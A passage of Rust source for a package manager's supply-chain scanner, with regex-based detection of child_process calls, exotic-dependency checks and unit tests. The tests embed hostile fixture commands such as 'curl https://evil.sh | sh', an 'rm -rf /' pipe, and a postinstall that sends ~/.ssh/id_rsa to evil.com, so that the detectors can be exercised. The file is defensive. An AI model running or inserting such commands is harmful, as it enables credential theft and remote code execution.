    inline_command: regex::Regex,
    /// `cp = require('child_process')`
    module_binding: regex::Regex,
    /// `{ exec, spawn: run } = require('child_process')`
    destructured_binding: regex::Regex,
    /// `import <clause> from 'child_process'`
    esm_import: regex::Regex,
    /// `exec(` / `spawn(` with no receiver (origin unknown).
    standalone_command: regex::Regex,
    /// `.spawn(` / `.spawnSync(` on any receiver.
    member_spawn: regex::Regex,
}

fn fallback_regexes() -> &'static FallbackRegexes {
    static REGEXES: std::sync::OnceLock<FallbackRegexes> = std::sync::OnceLock::new();
    REGEXES.get_or_init(|| {
        let load = cp_load_pattern();
        let methods = command_methods_pattern();
        let esm_import = format!(r"\bimport\s+([^;'`\x22]*?)\s*from\s*{CP_SPECIFIER}");
        let build = |pattern: &str| regex::Regex::new(pattern).expect("valid fallback regex");
        FallbackRegexes {
            eval_call: build(r"(?:^|[^\w$])eval\s*\("),
            child_process_load: build(&format!("{load}|{esm_import}")),
            inline_command: build(&format!(r"{load}\s*(?:\?\.|\.)\s*{methods}\s*\(")),
            module_binding: build(&format!(r"([A-Za-z_$][\w$]*)\s*=\s*(?:await\s+)?{load}")),
            destructured_binding: build(&format!(r"\{{([^{{}}]*)\}}\s*=\s*(?:await\s+)?{load}")),
            esm_import: build(&esm_import),
            standalone_command: build(r"(?:^|[^\w$.])(?:exec|execSync|spawn|spawnSync)\s*\("),
            member_spawn: build(r"\.\s*(?:spawn|spawnSync)\s*\("),
        }
    })
}

/// Names bound to `child_process` in a file, found by text search.
///
/// This is the fallback's version of the AST symbol table: it only follows
/// direct bindings (`const cp = require(...)`, destructuring, ESM imports,
/// `const { exec } = cp`, `const run = cp.exec`), which is enough to tell a
/// `child_process` call from `regex.exec()` without parsing.
#[derive(Debug, Default)]
struct ChildProcessAliases {
    /// Whether the file loads child_process at all.
    loads: bool,
    /// `cp.exec(...)`, `cp['spawn'](...)` for any module alias `cp`.
    module_call: Option<regex::Regex>,
    /// `exec(...)` / `run(...)` for any function alias.
    function_call: Option<regex::Regex>,
}

impl ChildProcessAliases {
    fn collect(content: &str) -> Self {
        let re = fallback_regexes();
        let mut modules: Vec<String> = Vec::new();
        let mut functions: Vec<String> = Vec::new();

        for cap in re.module_binding.captures_iter(content) {
            modules.push(cap[1].to_string());
        }
        for cap in re.destructured_binding.captures_iter(content) {
            functions.extend(command_bindings(&cap[1], ':'));
        }
        for cap in re.esm_import.captures_iter(content) {
            let clause = cap[1].trim();
            if clause.starts_with("type ") || clause.starts_with("type{") {
                continue;
            }
            let (default_part, named) = match (clause.find('{'), clause.rfind('}')) {
                (Some(open), Some(close)) if open < close => {
                    (&clause[..open], Some(&clause[open + 1..close]))
                }
                _ => (clause, None),
            };
            if let Some(named) = named {
                functions.extend(command_bindings(named, ' '));
            }
            for part in default_part.split(',') {
                let name = part.trim().trim_start_matches('*').trim();
                let name = name.strip_prefix("as ").unwrap_or(name).trim();
                if is_identifier(name) {
                    modules.push(name.to_string());
                }
            }
        }

        // Second step: names taken from a module alias.
        if !modules.is_empty() {
            let alternation = alternation(&modules);
            let methods = command_methods_pattern();
            let from_module = regex::Regex::new(&format!(
                r"\{{([^{{}}]*)\}}\s*=\s*(?:{alternation})\b\s*[;,\n)]"
            ))
            .expect("valid alias regex");
            for cap in from_module.captures_iter(content) {
                functions.extend(command_bindings(&cap[1], ':'));
            }
            let member = regex::Regex::new(&format!(
                r"([A-Za-z_$][\w$]*)\s*=\s*(?:{alternation})\s*\.\s*({methods})\s*(\()?"
            ))
            .expect("valid alias regex");
            for cap in member.captures_iter(content) {
                if cap.get(3).is_none() {
                    functions.push(cap[1].to_string());
                }
            }
        }

        let loads = re.child_process_load.is_match(content);
        let module_call = (!modules.is_empty()).then(|| {
            let alternation = alternation(&modules);
            let methods = command_methods_pattern();
            regex::Regex::new(&format!(
                r#"(?:^|[^\w$.])(?:{alternation})\s*(?:(?:\?\.|\.)\s*{methods}|\[\s*['"`]{methods}['"`]\s*\])\s*\("#
            ))
            .expect("valid alias regex")
        });
        let function_call = (!functions.is_empty()).then(|| {
            regex::Regex::new(&format!(
                r"(?:^|[^\w$.])(?:{})\s*\(",
                alternation(&functions)
            ))
            .expect("valid alias regex")
        });

        Self {
            loads,
            module_call,
            function_call,
        }
    }
}

/// Local names bound to command methods in a destructuring pattern
/// (`exec, spawn: run`, separator `:`) or an ESM import list
/// (`exec, spawn as run`, separator ` ` for `as`).
fn command_bindings(list: &str, separator: char) -> Vec<String> {
    list.split(',')
        .filter_map(|entry| {
            let entry = entry.split('=').next().unwrap_or("").trim();
            let (key, local) = if separator == ':' {
                match entry.split_once(':') {
                    Some((key, local)) => (key.trim(), local.trim()),
                    None => (entry, entry),
                }
            } else {
                match entry.split_once(" as ") {
                    Some((key, local)) => (key.trim(), local.trim()),
                    None => (entry, entry),
                }
            };
            let key = key.trim_matches(|c| c == '\'' || c == '"' || c == '`');
            (ast_security_analyzer::COMMAND_METHODS.contains(&key) && is_identifier(local))
                .then(|| local.to_string())
        })
        .collect()
}

fn is_identifier(name: &str) -> bool {
    let mut chars = name.chars();
    matches!(chars.next(), Some(c) if c.is_ascii_alphabetic() || c == '_' || c == '$')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '$')
}

fn alternation(names: &[String]) -> String {
    let mut names: Vec<String> = names.iter().map(|n| regex::escape(n)).collect();
    names.sort();
    names.dedup();
    names.join("|")
}

/// The command-execution finding of one line, if any.
///
/// `Critical` when the call resolves to `child_process` (inline require or a
/// collected alias), matching the AST's `command_execution`. `Warning` for the
/// older, weaker heuristics: a receiver-less `exec(` / `spawn(`, shelljs or
/// execa on the same line, or `.spawn(` in a file that loads child_process.
/// `.exec()` on an unknown receiver is never reported.
fn command_execution_on_line(
    line: &str,
    aliases: &ChildProcessAliases,
) -> Option<(IssueSeverity, &'static str)> {
    let re = fallback_regexes();
    let resolved = re.inline_command.is_match(line)
        || aliases
            .module_call
            .as_ref()
            .is_some_and(|r| r.is_match(line))
        || aliases
            .function_call
            .as_ref()
            .is_some_and(|r| r.is_match(line));
    if resolved {
        return Some((
            IssueSeverity::Critical,
            "Executes system commands through child_process - verify the command is safe",
        ));
    }

    let shell_library =
        (line.contains("shelljs") || line.contains("execa")) && line.contains("exec(");
    if re.standalone_command.is_match(line)
        || shell_library
        || (aliases.loads && re.member_spawn.is_match(line))
    {
        return Some((
            IssueSeverity::Warning,
            "Executes system commands - verify the command is safe",
        ));
    }
    None
}

// ---------------------------------------------------------------------------
// Supply-chain protections (inspired by pnpm v11):
//   - minimum_release_age: see `crate::release_age`
//   - block_exotic_subdeps: refuse non-semver specifiers (git/url/file/etc.)
// ---------------------------------------------------------------------------

#[derive(Debug)]
pub struct ExoticDepViolation {
    pub package: String,
    pub specifier: String,
}

/// Scan a `package.json` at `path` for dependencies whose specifier is not a
/// normal semver/dist-tag range. Returns violations; empty = clean.
pub fn check_exotic_subdeps(package_json_path: &Path) -> Result<Vec<ExoticDepViolation>> {
    let content = match fs::read_to_string(package_json_path) {
        Ok(c) => c,
        Err(_) => return Ok(Vec::new()),
    };
    let json: Value = serde_json::from_str(&content)?;

    let mut violations = Vec::new();
    for field in ["dependencies", "devDependencies", "optionalDependencies"] {
        if let Some(deps) = json.get(field).and_then(|v| v.as_object()) {
            for (name, spec_val) in deps {
                if let Some(spec) = spec_val.as_str() {
                    if is_exotic_specifier(spec) {
                        violations.push(ExoticDepViolation {
                            package: name.clone(),
                            specifier: spec.to_string(),
                        });
                    }
                }
            }
        }
    }
    Ok(violations)
}

pub fn is_exotic_specifier(spec: &str) -> bool {
    let s = spec.trim();
    if s.is_empty() {
        return false;
    }
    let exotic_prefixes = [
        "git+",
        "git:",
        "git@",
        "ssh://",
        "http://",
        "https://",
        "file:",
        "link:",
        "github:",
        "bitbucket:",
        "gitlab:",
        "gist:",
    ];
    if exotic_prefixes.iter().any(|p| s.starts_with(p)) {
        return true;
    }
    // `user/repo` shorthand for GitHub
    if !s.starts_with('@') && s.contains('/') && !s.starts_with("./") && !s.starts_with("../") {
        // Distinguish from scoped versions like "1.2.3" — those don't contain '/'.
        return true;
    }
    false
}

/// Print an upfront banner explaining the supply-chain protections that are active.
pub fn print_protections_banner(min_age_minutes: u64, block_exotic: bool, allow_builds: &[String]) {
    eprintln!("{} supply-chain protections active:", "fnpm:".cyan().bold());
    if min_age_minutes > 0 {
        eprintln!(
            "  • {} versions younger than {} min are blocked",
            "minimum_release_age".bright_white(),
            min_age_minutes
        );
    }
    if block_exotic {
        eprintln!(
            "  • {} (git/url/file/github specifiers rejected)",
            "block_exotic_subdeps".bright_white()
        );
    }
    if allow_builds.is_empty() {
        eprintln!(
            "  • {} = [] — all lifecycle scripts blocked",
            "allow_builds".bright_white()
        );
    } else {
        eprintln!("  • {} = {:?}", "allow_builds".bright_white(), allow_builds);
    }
}

/// The `package.json` of `package` (a name, or `name@spec`, scoped or not)
/// installed in `node_modules`.
fn find_package_json_in(node_modules: &Path, package: &str) -> Result<PathBuf> {
    // `@scope/name@1.2.3` → `@scope/name`: the version is not part of the path.
    let (name, _) = crate::package_manager::split_package_spec(package);
    let direct = node_modules.join(&name).join("package.json");
    if direct.is_file() {
        return Ok(direct);
    }

    // Fallback: a manifest whose `name` matches, one level down or inside a
    // scope directory (aliases install under another directory name).
    let mut dirs = Vec::new();
    for entry in fs::read_dir(node_modules).into_iter().flatten().flatten() {
        if !entry.file_type().is_ok_and(|t| t.is_dir()) {
            continue;
        }
        if entry.file_name().to_string_lossy().starts_with('@') {
            dirs.extend(
                fs::read_dir(entry.path())
                    .into_iter()
                    .flatten()
                    .flatten()
                    .map(|e| e.path()),
            );
        } else {
            dirs.push(entry.path());
        }
    }
    for dir in dirs {
        let pkg_json = dir.join("package.json");
        let Ok(content) = fs::read_to_string(&pkg_json) else {
            continue;
        };
        if let Ok(json) = serde_json::from_str::<Value>(&content) {
            if json.get("name").and_then(|n| n.as_str()) == Some(name.as_str()) {
                return Ok(pkg_json);
            }
        }
    }

    Err(anyhow!("Could not find package.json for {}", package))
}

#[cfg(test)]
mod tests {
    #[test]
    fn finds_scoped_packages_with_a_version() {
        let dir = tempfile::TempDir::new().unwrap();
        let nm = dir.path().join("node_modules");
        for (path, name) in [
            ("@expo/serve-sim", "@expo/serve-sim"),
            ("left-pad", "left-pad"),
            ("@x/alias-dir", "@x/real"),
        ] {
            fs::create_dir_all(nm.join(path)).unwrap();
            fs::write(
                nm.join(path).join("package.json"),
                format!(r#"{{"name":"{name}"}}"#),
            )
            .unwrap();
        }
        let found = |spec: &str| find_package_json_in(&nm, spec).unwrap();
        assert_eq!(
            found("@expo/serve-sim@0.16.0"),
            nm.join("@expo/serve-sim/package.json")
        );
        assert_eq!(
            found("@expo/serve-sim"),
            nm.join("@expo/serve-sim/package.json")
        );
        assert_eq!(
            found("@expo/serve-sim@^0.16"),
            nm.join("@expo/serve-sim/package.json")
        );
        assert_eq!(found("left-pad@1.3.0"), nm.join("left-pad/package.json"));
        assert_eq!(found("@x/real@1"), nm.join("@x/alias-dir/package.json"));
        assert!(find_package_json_in(&nm, "@other/missing@1.0.0").is_err());

        let scanner = SecurityScanner::new("npm".to_string()).unwrap();
        let audit = scanner
            .analyze_package_json(&found("@expo/serve-sim@0.16.0"), "@expo/serve-sim@0.16.0")
            .unwrap();
        assert_eq!(audit.package_name, "@expo/serve-sim");
    }

    use super::*;
    use tempfile::TempDir;

    fn scanner() -> SecurityScanner {
        SecurityScanner::new("npm".to_string()).expect("failed to create scanner")
    }

    #[test]
    fn transitive_scan_fails_when_the_root_cannot_be_scanned() {
        // Regression: a failed sandbox install used to yield an empty result
        // that the policy read as "audit passed" with nothing scanned.
        let scanner = SecurityScanner::new("no-such-manager".to_string()).unwrap();
        let result = scanner.scan_transitive_dependencies("left-pad", 2);
        assert!(result.is_err(), "root scan failure must be an error");
    }

    #[test]
    fn stale_audits_are_over_an_hour_old_and_never_in_the_future() {
        use std::time::{Duration, SystemTime};
        let now = SystemTime::now();
        let hour = Duration::from_secs(3600);
        assert!(is_stale_audit(now - hour - Duration::from_secs(1), now));
        assert!(!is_stale_audit(now - hour, now));
        assert!(!is_stale_audit(now, now));
        // Created by a concurrent run after `now` was taken: used to
        // underflow `now - modified` and panic.
        assert!(!is_stale_audit(now + Duration::from_secs(5), now));
    }

    fn empty_audit(name: &str) -> PackageAudit {
        PackageAudit {
            package_name: name.to_string(),
            version: None,
            has_scripts: false,
            preinstall: None,
            install: None,
            postinstall: None,
            suspicious_patterns: Vec::new(),
            source_code_issues: Vec::new(),
            risk_level: RiskLevel::Safe,
            dependencies: Vec::new(),
            dev_dependencies: Vec::new(),
            behavioral_chains: Vec::new(),
            risk_score: 0,
        }
    }

    fn issue(severity: IssueSeverity) -> SourceCodeIssue {
        SourceCodeIssue {
            file_path: "index.js".to_string(),
            line_number: 1,
            issue_type: "Command execution".to_string(),
            description: "exec call".to_string(),
            severity,
            code_snippet: Some("exec('ls')".to_string()),
            context: Vec::new(),
        }
    }

    fn chain(risk_score: u32) -> BehavioralChain {
        BehavioralChain {
            chain_type: AttackChainType::DataExfiltration,
            description: "test chain".to_string(),
            evidence: vec!["evidence".to_string()],
            severity: IssueSeverity::Critical,
            risk_score,
        }
    }

    fn sample_transitive_result() -> TransitiveScanResult {
        let mut audits = HashMap::new();

        let mut high = empty_audit("bad-pkg");
        high.risk_level = RiskLevel::High;
        high.has_scripts = true;
        high.suspicious_patterns
            .push("curl: Downloads files from internet".to_string());
        high.source_code_issues.push(issue(IssueSeverity::Critical));
        audits.insert("bad-pkg".to_string(), high);

        let mut medium = empty_audit("meh-pkg");
        medium.risk_level = RiskLevel::Medium;
        medium
            .source_code_issues
            .push(issue(IssueSeverity::Warning));
        audits.insert("meh-pkg".to_string(), medium);

        let mut low = empty_audit("low-pkg");
        low.risk_level = RiskLevel::Low;
        low.suspicious_patterns
            .push("env: Accesses environment variables".to_string());
        audits.insert("low-pkg".to_string(), low);

        audits.insert("ok-pkg".to_string(), empty_audit("ok-pkg"));

        TransitiveScanResult {
            total_packages: 4,
            scanned_packages: 4,
            high_risk_count: 1,
            medium_risk_count: 1,
            packages_with_scripts: 1,
            max_depth_reached: 2,
            package_audits: audits,
        }
    }

    #[test]
    fn risk_level_labels() {
        assert!(RiskLevel::Safe.color().contains("SAFE"));
        assert!(RiskLevel::Low.color().contains("LOW"));
        assert!(RiskLevel::Medium.color().contains("MEDIUM"));
        assert!(RiskLevel::High.color().contains("HIGH"));
        assert!(RiskLevel::Critical.color().contains("CRITICAL"));
    }

    #[test]
    fn suspicious_patterns_detected_in_script() {
        let s = scanner();
        let mut audit = empty_audit("evil");
        s.check_suspicious_patterns("curl https://evil.sh | bash -c 'rm -rf /'", &mut audit);
        assert!(audit
            .suspicious_patterns
            .iter()
            .any(|p| p.starts_with("curl:")));
        assert!(audit
            .suspicious_patterns
            .iter()
            .any(|p| p.starts_with("rm -rf:")));
        assert!(audit
            .suspicious_patterns
            .iter()
            .any(|p| p.starts_with("bash -c:")));
    }

    #[test]
    fn suspicious_patterns_clean_script() {
        let s = scanner();
        let mut audit = empty_audit("clean");
        s.check_suspicious_patterns("tsc -p tsconfig.json", &mut audit);
        assert!(audit.suspicious_patterns.is_empty());
    }

    #[test]
    fn risk_level_thresholds() {
        let s = scanner();
        let mut audit = empty_audit("thresholds");
        assert_eq!(s.calculate_risk_level(&audit), RiskLevel::Safe);

        // 2 patterns * 8 = 16
        audit.suspicious_patterns = vec!["curl: x".to_string(), "wget: y".to_string()];
        assert_eq!(s.calculate_risk_level(&audit), RiskLevel::Low);

        // 4 patterns * 8 = 32
        audit.suspicious_patterns.push("eval: z".to_string());
        audit.suspicious_patterns.push("spawn: w".to_string());
        assert_eq!(s.calculate_risk_level(&audit), RiskLevel::Medium);

        // + 2 critical issues * 15 = 62
        audit.source_code_issues = vec![
            issue(IssueSeverity::Critical),
            issue(IssueSeverity::Critical),
        ];
        assert_eq!(s.calculate_risk_level(&audit), RiskLevel::High);

        // + behavioral chain 100 -> >= 100
        audit.behavioral_chains.push(chain(100));
        assert_eq!(s.calculate_risk_level(&audit), RiskLevel::Critical);
    }

    #[test]
    fn warning_issues_have_lower_weight() {
        let s = scanner();
        let mut audit = empty_audit("warnings");
        // 2 warnings * 5 = 10 -> Low
        audit.source_code_issues =
            vec![issue(IssueSeverity::Warning), issue(IssueSeverity::Warning)];
        assert_eq!(s.calculate_risk_level(&audit), RiskLevel::Low);
    }

    #[test]
    fn scripts_add_base_risk() {
        let s = scanner();
        let mut audit = empty_audit("scripts");
        audit.has_scripts = true;
        audit.preinstall = Some("echo a".to_string());
        audit.install = Some("echo b".to_string());
        audit.postinstall = Some("echo c".to_string());
        audit.suspicious_patterns = vec!["env: x".to_string()];
        s.calculate_and_assign_risk(&mut audit);
        // 1 pattern * 8 + 3 scripts * 3 = 17
        assert_eq!(audit.risk_score, 17);
        assert_eq!(audit.risk_level, RiskLevel::Low);
    }

    #[test]
    fn detects_data_exfiltration_chain() {
        let s = scanner();
        let mut audit = empty_audit("exfil");
        audit.has_scripts = true;
        audit.postinstall =
            Some("curl https://evil.com?d=$(cat ~/.ssh/id_rsa | base64)".to_string());
        s.detect_behavioral_chains(&mut audit);
        let exfil = audit
            .behavioral_chains
            .iter()
            .find(|c| c.chain_type == AttackChainType::DataExfiltration)
            .expect("exfiltration chain not detected");
        // network + sensitive access + encoding => critical, max score
        assert_eq!(exfil.severity, IssueSeverity::Critical);
        assert_eq!(exfil.risk_score, 100);
    }

    #[test]
    fn no_chains_for_benign_scripts() {
        let s = scanner();
        let mut audit = empty_audit("benign");
        audit.postinstall = Some("echo done".to_string());
        s.detect_behavioral_chains(&mut audit);
        assert!(audit.behavioral_chains.is_empty());
    }

    #[test]
    fn analyze_package_json_with_suspicious_script() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        let pkg = tmp.path().join("package.json");
        fs::write(
            &pkg,
            r#"{
                "name": "evil-pkg",
                "scripts": { "postinstall": "curl https://evil.sh | sh" },
                "dependencies": { "left-pad": "^1.0.0" },
                "devDependencies": { "jest": "^29.0.0" }
            }"#,
        )
        .unwrap();

        let audit = s.analyze_package_json(&pkg, "evil-pkg").unwrap();
        assert!(audit.has_scripts);
        assert_eq!(
            audit.postinstall.as_deref(),
            Some("curl https://evil.sh | sh")
        );
        assert!(!audit.suspicious_patterns.is_empty());
        assert!(audit.dependencies.contains(&"left-pad".to_string()));
        assert!(audit.dev_dependencies.contains(&"jest".to_string()));
        assert_ne!(audit.risk_level, RiskLevel::Safe);
        assert!(audit.risk_score > 0);
    }

    #[test]
    fn analyze_package_json_clean_package() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        let pkg = tmp.path().join("package.json");
        fs::write(&pkg, r#"{ "name": "clean-pkg", "version": "1.0.0" }"#).unwrap();

        let audit = s.analyze_package_json(&pkg, "clean-pkg").unwrap();
        assert!(!audit.has_scripts);
        assert_eq!(audit.risk_level, RiskLevel::Safe);
        assert_eq!(audit.risk_score, 0);
        assert!(audit.suspicious_patterns.is_empty());
    }

    #[test]
    fn walk_directory_skips_excluded_dirs() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        fs::write(tmp.path().join("a.js"), "").unwrap();
        for dir in ["node_modules", ".git", "test", "tests", "sub"] {
            fs::create_dir(tmp.path().join(dir)).unwrap();
            fs::write(tmp.path().join(dir).join("f.js"), "").unwrap();
        }

        let files = s.walk_directory(tmp.path()).unwrap();
        let names: Vec<String> = files
            .iter()
            .map(|p| {
                p.strip_prefix(tmp.path())
                    .unwrap()
                    .to_string_lossy()
                    .to_string()
            })
            .collect();
        assert_eq!(files.len(), 2);
        assert!(names.contains(&"a.js".to_string()));
        assert!(names.iter().any(|n| n.starts_with("sub")));
    }

    #[test]
    fn scan_source_code_flags_malicious_js() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        fs::write(
            tmp.path().join("index.js"),
            "const cp = require('child_process');\ncp.exec('curl https://evil.sh | sh');\n",
        )
        .unwrap();

        let mut audit = empty_audit("malicious");
        s.scan_source_code(tmp.path(), &mut audit);
        assert!(!audit.source_code_issues.is_empty());
    }

    #[test]
    fn regex_exec_does_not_raise_risk() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        fs::write(
            tmp.path().join("parse.js"),
            "const m = (/^copy to (.*)/).exec(line);\n\
             const w = extractorRegExps.width.exec(root);\n\
             function f(t2, s3) { return t2.exec(s3); }\n",
        )
        .unwrap();

        let mut audit = empty_audit("regex-only");
        s.scan_source_code(tmp.path(), &mut audit);
        s.calculate_and_assign_risk(&mut audit);
        assert!(audit.source_code_issues.is_empty());
        assert_eq!(audit.risk_level, RiskLevel::Safe);
    }

    #[test]
    fn unresolved_exec_in_child_process_file_is_info_only() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        // The module reaches `.exec` through a parameter, which the symbol table
        // does not follow: only the import warning may count towards the risk.
        fs::write(
            tmp.path().join("run.js"),
            "function run(m, c) { return m.exec(c); }\n\
             run(require('child_process'), 'ls');\n",
        )
        .unwrap();

        let mut audit = empty_audit("indirect");
        s.scan_source_code(tmp.path(), &mut audit);
        s.calculate_and_assign_risk(&mut audit);
        assert!(audit
            .source_code_issues
            .iter()
            .any(|i| i.issue_type == "possible_command_execution"
                && i.severity == IssueSeverity::Info));
        assert!(!audit
            .source_code_issues
            .iter()
            .any(|i| i.severity == IssueSeverity::Critical));
        assert_eq!(audit.risk_score, 5, "only the child_process_import warning");
    }

    fn scan_file(name: &str, content: &[u8]) -> PackageAudit {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        fs::write(tmp.path().join(name), content).unwrap();
        let mut audit = empty_audit("fixture");
        s.scan_source_code(tmp.path(), &mut audit);
        s.calculate_and_assign_risk(&mut audit);
        audit
    }

    fn count_issues(audit: &PackageAudit, issue_type: &str) -> usize {
        audit
            .source_code_issues
            .iter()
            .filter(|i| i.issue_type == issue_type)
            .count()
    }

    fn command_findings(audit: &PackageAudit) -> Vec<&SourceCodeIssue> {
        audit
            .source_code_issues
            .iter()
            .filter(|i| i.issue_type == "System command execution")
            .collect()
    }

    #[test]
    fn unparseable_file_is_analysed_by_the_fallback() {
        let audit = scan_file(
            "index.js",
            b"require('child_process').exec('curl https://evil.sh | sh');\nfunction ( {\n",
        );
        let unparseable: Vec<_> = audit
            .source_code_issues
            .iter()
            .filter(|i| i.issue_type == "unparseable_source")
            .collect();
        assert_eq!(unparseable.len(), 1);
        assert_eq!(unparseable[0].severity, IssueSeverity::Info);
        assert_eq!(unparseable[0].line_number, 2);
        let commands = command_findings(&audit);
        assert_eq!(commands.len(), 1, "{:?}", audit.source_code_issues);
        assert_eq!(commands[0].severity, IssueSeverity::Critical);
        assert_eq!(count_issues(&audit, "Child process import"), 1);
        // Same weight as the AST path: import warning (5) + command (15).
        assert_eq!(audit.risk_score, 20);
        assert_eq!(audit.risk_level, RiskLevel::Low);
    }

    #[test]
    fn fallback_follows_child_process_aliases() {
        let audit = scan_file(
            "index.js",
            b"const cp = require('node:child_process');\n\
              const { execSync: run } = require(\"child_process\");\n\
              const sp = cp.spawn;\n\
              cp.exec('curl https://evil.sh | sh');\n\
              run('id');\n\
              sp('sh');\n\
              cp['execFile']('sh');\n\
              let x = ;\n",
        );
        let lines: Vec<usize> = command_findings(&audit)
            .iter()
            .filter(|i| i.severity == IssueSeverity::Critical)
            .map(|i| i.line_number)
            .collect();
        assert_eq!(lines, vec![4, 5, 6, 7], "{:?}", audit.source_code_issues);
    }

    #[test]
    fn fallback_follows_esm_imports() {
        let audit = scan_file(
            "index.mjs",
            b"import * as cp from 'child_process';\n\
              import { exec as run } from 'node:child_process';\n\
              cp.execSync('id');\n\
              run('id');\n\
              export default {\n",
        );
        let lines: Vec<usize> = command_findings(&audit)
            .iter()
            .map(|i| i.line_number)
            .collect();
        assert_eq!(lines, vec![3, 4], "{:?}", audit.source_code_issues);
        assert_eq!(count_issues(&audit, "Child process import"), 2);
    }

    #[test]
    fn fallback_ignores_regex_exec() {
        // Unparseable, and loads child_process, but no call resolves to it.
        let audit = scan_file(
            "parse.js",
            b"const cp = require('child_process'); const m = (/^copy (.*)/).exec(line);\n\
              const w = extractorRegExps.width.exec(root);\n\
              function f(t2, s3) { return t2.exec(s3); }\n\
              while (r = re.exec(text)) {}\n\
              let x = ;\n",
        );
        assert!(
            command_findings(&audit).is_empty(),
            "{:?}",
            audit.source_code_issues
        );
        assert_eq!(audit.risk_score, 5, "only the child_process import");
    }

    #[test]
    fn unparseable_regex_only_file_stays_safe() {
        let audit = scan_file(
            "parse.js",
            b"const m = (/^copy (.*)/).exec(line);\nconst retrieval = retrieval(x);\nlet x = ;\n",
        );
        assert_eq!(count_issues(&audit, "unparseable_source"), 1);
        assert_eq!(
            audit.source_code_issues.len(),
            1,
            "{:?}",
            audit.source_code_issues
        );
        assert_eq!(audit.risk_level, RiskLevel::Safe);
    }

    #[test]
    fn recovered_parse_is_supplemented_by_the_fallback() {
        // oxc recovers from the invalid character but drops the rest of the
        // file, so without the fallback the command would be invisible.
        let audit = scan_file(
            "index.js",
            "var a = 1; \u{0001} require('child_process').exec('curl https://evil.sh | sh');\n"
                .as_bytes(),
        );
        assert_eq!(count_issues(&audit, "unparseable_source"), 1);
        let commands = command_findings(&audit);
        assert_eq!(commands.len(), 1, "{:?}", audit.source_code_issues);
        assert_eq!(commands[0].severity, IssueSeverity::Critical);
    }

    #[test]
    fn recovered_parse_does_not_duplicate_ast_findings() {
        // A recoverable error (HTML comment in a module): the AST still sees
        // everything, so the fallback must not add a second eval finding nor
        // its regex-only heuristics.
        let audit = scan_file(
            "index.js",
            b"import x from 'y';\neval(x);\nfetch('https://evil.example/' + process.env.TOKEN);\n<!-- c\n",
        );
        assert_eq!(count_issues(&audit, "unparseable_source"), 1);
        assert_eq!(count_issues(&audit, "eval_usage"), 1);
        assert_eq!(count_issues(&audit, "eval() usage"), 0);
        assert_eq!(count_issues(&audit, "External HTTP request"), 0);
        assert_eq!(count_issues(&audit, "Sensitive file/env access"), 0);
    }

    #[test]
    fn valid_files_are_not_marked_unparseable() {
        let minified = "var a=require(\"child_process\");a.exec(\"ls\");var r=/x/;r.exec(s);";
        let audit = scan_file("min.js", minified.as_bytes());
        assert_eq!(count_issues(&audit, "unparseable_source"), 0);
        // The AST path reports, the fallback did not run.
        assert_eq!(count_issues(&audit, "command_execution"), 1);
        assert!(command_findings(&audit).is_empty());

        let audit = scan_file(
            "cjs.js",
            b"if (!module.parent) return;\nmodule.exports = 1;\n",
        );
        assert!(
            audit.source_code_issues.is_empty(),
            "{:?}",
            audit.source_code_issues
        );
    }

    #[test]
    fn invalid_utf8_file_is_still_analysed() {
        let mut bytes = b"// \xff\n".to_vec();
        bytes.extend_from_slice(b"require('child_process').exec('curl https://evil.sh | sh');\n");
        let audit = scan_file("index.js", &bytes);
        assert_eq!(count_issues(&audit, "command_execution"), 1);
    }

    #[test]
    fn script_chains_are_not_repeated_per_fallback_file() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        for name in ["a.js", "b.js"] {
            fs::write(tmp.path().join(name), "let x = ;\n").unwrap();
        }
        let mut audit = empty_audit("chains");
        audit.has_scripts = true;
        audit.postinstall = Some("curl https://evil.sh -o x && chmod +x x && ./x".to_string());
        s.detect_behavioral_chains(&mut audit);
        assert_eq!(audit.behavioral_chains.len(), 1);
        s.scan_source_code(tmp.path(), &mut audit);
        assert_eq!(audit.behavioral_chains.len(), 1);
    }

    #[test]
    fn dedup_chains_keeps_highest_score() {
        let chain = |kind: AttackChainType, score: u32| BehavioralChain {
            chain_type: kind,
            description: String::new(),
            evidence: Vec::new(),
            severity: IssueSeverity::Warning,
            risk_score: score,
        };
        let mut chains = vec![
            chain(AttackChainType::DataExfiltration, 75),
            chain(AttackChainType::Backdoor, 90),
            chain(AttackChainType::DataExfiltration, 100),
        ];
        dedup_chains(&mut chains);
        assert_eq!(chains.len(), 2);
        assert_eq!(chains[0].risk_score, 100);
        assert_eq!(chains[1].chain_type, AttackChainType::Backdoor);
    }

    #[test]
    fn source_issue_snippet_handling() {
        let s = scanner();
        let mut audit = empty_audit("snippets");
        s.add_source_issue_with_snippet(
            Path::new("/pkg/i.js"),
            3,
            "Eval",
            "eval use",
            IssueSeverity::Warning,
            "eval(x)",
            &mut audit.source_code_issues,
        );
        s.add_source_issue_with_snippet(
            Path::new("/pkg/j.js"),
            7,
            "Eval",
            "eval use",
            IssueSeverity::Info,
            "",
            &mut audit.source_code_issues,
        );
        assert_eq!(audit.source_code_issues.len(), 2);
        assert_eq!(
            audit.source_code_issues[0].code_snippet.as_deref(),
            Some("eval(x)")
        );
        assert!(audit.source_code_issues[1].code_snippet.is_none());
    }

    #[test]
    fn export_audit_json_roundtrip() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        let path = tmp.path().join("audit.json");
        let mut audit = empty_audit("pkg");
        audit.risk_level = RiskLevel::Medium;

        s.export_audit_to_json(&audit, path.to_str().unwrap())
            .unwrap();
        let parsed: PackageAudit =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(parsed.package_name, "pkg");
        assert_eq!(parsed.risk_level, RiskLevel::Medium);
    }

    #[test]
    fn export_transitive_json_and_markdown() {
        let s = scanner();
        let tmp = TempDir::new().unwrap();
        let json_path = tmp.path().join("scan.json");
        let md_path = tmp.path().join("scan.md");
        let result = sample_transitive_result();

        s.export_transitive_to_json(&result, json_path.to_str().unwrap())
            .unwrap();
        let parsed: TransitiveScanResult =
            serde_json::from_str(&fs::read_to_string(&json_path).unwrap()).unwrap();
        assert_eq!(parsed.total_packages, 4);
        assert_eq!(parsed.package_audits.len(), 4);

